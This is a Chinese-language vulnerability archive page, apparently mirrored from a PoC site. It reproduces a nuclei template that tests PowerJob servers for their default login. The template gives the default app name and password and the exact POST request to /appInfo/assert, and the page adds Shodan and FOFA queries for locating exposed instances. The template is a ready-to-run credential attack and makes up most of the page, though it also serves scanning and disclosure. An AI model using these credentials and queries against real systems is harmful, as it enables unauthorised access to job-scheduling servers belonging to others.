---
title: 'powerjob-default-login: PowerJob - Default Login'
cve: ''
severity: 高危
type: ''
vendor: powerjob
product: PowerJob
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/powerjob-default-login.yaml
biupoc_url: https://poc.biu.life/ti/GbYBHpVHakfaMHjjV_ZOHfVL-gipYLjwwhkdX-TSldueFQZskXnK_XRQrsOKkju_MR_eZw3_At-ZmUsaZs9p
references:
- https://s4e.io/tools/powerjob-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/powerjob-default-login.yaml
- https://github.com/PowerJob/PowerJob
- https://www.sentinelone.com/vulnerability-database/cve-2025-11581/
- https://github.com/PowerJob/PowerJob/issues/1127
---

# powerjob-default-login: PowerJob - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GbYBHpVHakfaMHjjV_ZOHfVL-gipYLjwwhkdX-TSldueFQZskXnK_XRQrsOKkju_MR_eZw3_At-ZmUsaZs9p) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PowerJob
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PowerJob default login credentials were discovered.shodan: http.title:"PowerJob"fofa: title="PowerJob"

## PoC

```yaml
id: powerjob-default-login

info:
  name: PowerJob - Default Login
  author: j4vaovo
  severity: high
  description: |
    PowerJob default login credentials were discovered.
  reference:
    - https://www.yuque.com/powerjob/guidence/trial
  classification:
    cpe: cpe:2.3:a:powerjob:powerjob:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: powerjob
    product: powerjob
    shodan-query: http.title:"PowerJob"
    fofa-query: title="PowerJob"
  tags: powerjob,default-login,vuln

http:
  - raw:
      - |
        POST /appInfo/assert HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"appName":{{username}},"password":{{password}}}

    attack: pitchfork
    payloads:
      username:
        - '"powerjob-worker-samples"'
      password:
        - '"powerjob123"'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"success":true,"data":'

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008d4fd387b1037d3958bdb972eeb05089b682418046bbdc1fe8433a9b7e4bb7ed022032e3e7bb9766c61f404185953661c6c48be368437e11fb7c26623ba62332d3bf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_powerjob-default-login-powerjob-default-login.yaml`](../../pocs/2025/2025_powerjob-default-login-powerjob-default-login.yaml)


## 参考链接

- https://s4e.io/tools/powerjob-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/powerjob-default-login.yaml
- https://github.com/PowerJob/PowerJob
- https://www.sentinelone.com/vulnerability-database/cve-2025-11581/
- https://github.com/PowerJob/PowerJob/issues/1127
